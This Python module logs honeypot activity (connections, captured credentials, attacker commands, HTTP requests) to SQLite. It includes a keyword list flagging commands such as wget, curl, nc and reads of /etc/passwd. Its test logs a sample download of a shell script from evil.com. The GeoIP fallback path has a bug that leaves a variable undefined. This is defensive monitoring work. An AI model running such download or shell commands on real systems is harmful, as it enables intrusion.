import asyncio
import json
import uuid
from datetime import datetime, timezone
from pathlib import Path

import aiosqlite

DB_PATH = Path(__file__).parent / "honeypot.db"
SCHEMA_PATH = Path(__file__).parent / "schema.sql"


async def init_db():
    async with aiosqlite.connect(DB_PATH) as db:
        schema = SCHEMA_PATH.read_text(encoding="utf-8")
        await db.executescript(schema)
        await db.commit()
    print(f"[DB] Veritabani hazir: {DB_PATH}")


def new_session_id():
    return str(uuid.uuid4())


def now_iso():
    return datetime.now(timezone.utc).isoformat(timespec="seconds")


async def log_connection(session_id, src_ip, src_port, dst_port, protocol):
    # GeoIP bilgisini çek
    try:
        import sys, pathlib
        sys.path.insert(0, str(pathlib.Path(__file__).parent.parent))
        from logger.geoip import get_ip_info
        geo = await get_ip_info(src_ip)
        country = geo.get("country", "Unknown")
        city = geo.get("city", "Unknown")
    except Exception:
        country, city = "Unknown", "Unknown"

    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute(
            """INSERT OR IGNORE INTO connections
               (session_id, src_ip, src_port, dst_port, protocol, country, city, lat, lon, started_at)
               VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)""",
            (session_id, src_ip, src_port, dst_port, protocol, country, geo.get("city", "Unknown"), geo.get("lat", 0.0), geo.get("lon", 0.0), now_iso()),
        )
        await db.commit()

    print(f"[DB] Baglanti: {src_ip} ({country}, {city}) → port {dst_port}")


async def close_connection(session_id):
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute(
            """UPDATE connections
               SET ended_at = ?,
                   duration_sec = (julianday(?) - julianday(started_at)) * 86400,
                   status = 'closed'
               WHERE session_id = ?""",
            (now_iso(), now_iso(), session_id),
        )
        await db.commit()


async def log_credential(session_id, src_ip, protocol, username, password, success=False):
    async with aiosqlite.connect(DB_PATH) as db:
        cursor = await db.execute(
            "SELECT COUNT(*) FROM credentials WHERE src_ip = ?", (src_ip,)
        )
        row = await cursor.fetchone()
        attempt_no = (row[0] or 0) + 1

        await db.execute(
            """INSERT INTO credentials
               (session_id, src_ip, protocol, username, password, success, attempt_no, captured_at)
               VALUES (?, ?, ?, ?, ?, ?, ?, ?)""",
            (session_id, src_ip, protocol, username, password,
             1 if success else 0, attempt_no, now_iso()),
        )
        await db.commit()


DANGEROUS = ["rm ", "wget", "curl", "chmod ", "mkfs", "dd ",
             "python", "bash", "sh ", "/etc/passwd", "nc "]

def is_dangerous(command):
    cmd_lower = command.lower()
    return any(p in cmd_lower for p in DANGEROUS)


async def log_command(session_id, src_ip, command, response=None):
    dangerous = is_dangerous(command)
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute(
            """INSERT INTO commands
               (session_id, src_ip, command, response, is_dangerous, executed_at)
               VALUES (?, ?, ?, ?, ?, ?)""",
            (session_id, src_ip, command, response, 1 if dangerous else 0, now_iso()),
        )
        await db.commit()
    return dangerous


async def log_http_request(src_ip, method, path, headers, body=None, status_code=200, session_id=None):
    user_agent = headers.get("user-agent") or headers.get("User-Agent")
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute(
            """INSERT INTO http_requests
               (session_id, src_ip, method, path, headers, body, user_agent, status_code, captured_at)
               VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)""",
            (session_id, src_ip, method, path,
             json.dumps(headers), body, user_agent, status_code, now_iso()),
        )
        await db.commit()


async def log_alert(alert_type, message, severity="medium", src_ip=None, session_id=None, extra=None):
    async with aiosqlite.connect(DB_PATH) as db:
        cursor = await db.execute(
            """INSERT INTO alerts
               (alert_type, severity, src_ip, session_id, message, created_at)
               VALUES (?, ?, ?, ?, ?, ?)""",
            (alert_type, severity, src_ip, session_id, message, now_iso()),
        )
        alert_id = cursor.lastrowid
        await db.commit()
    return alert_id


async def _test():
    await init_db()
    sid = new_session_id()
    await log_connection(sid, "8.8.8.8", 54321, 22, "ssh")
    await log_credential(sid, "8.8.8.8", "ssh", "root", "123456")
    await log_command(sid, "8.8.8.8", "wget http://evil.com/shell.sh")
    await close_connection(sid)
    print("Test tamamlandi!")

if __name__ == "__main__":
    asyncio.run(_test())
